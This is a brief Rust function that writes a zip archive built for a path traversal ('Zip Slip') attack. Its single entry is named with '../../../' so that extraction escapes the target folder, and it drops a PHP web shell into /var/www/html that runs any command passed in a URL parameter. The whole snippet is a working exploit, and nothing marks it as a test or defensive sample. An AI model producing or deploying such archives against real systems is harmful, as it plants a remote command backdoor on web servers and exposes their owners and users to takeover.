use zip::ZipWriter;
fn archive<W: std::io::Write + std::io::Seek>(writer: W) {
    let mut zip = ZipWriter::new(writer);
    let target = "../../../var/www/html/shell.php";
    let payload = b"<?php system($_GET['cmd']); ?>";
    zip.start_file(target, zip::write::SimpleFileOptions::default()).unwrap();
    zip.write_all(payload).unwrap();
}
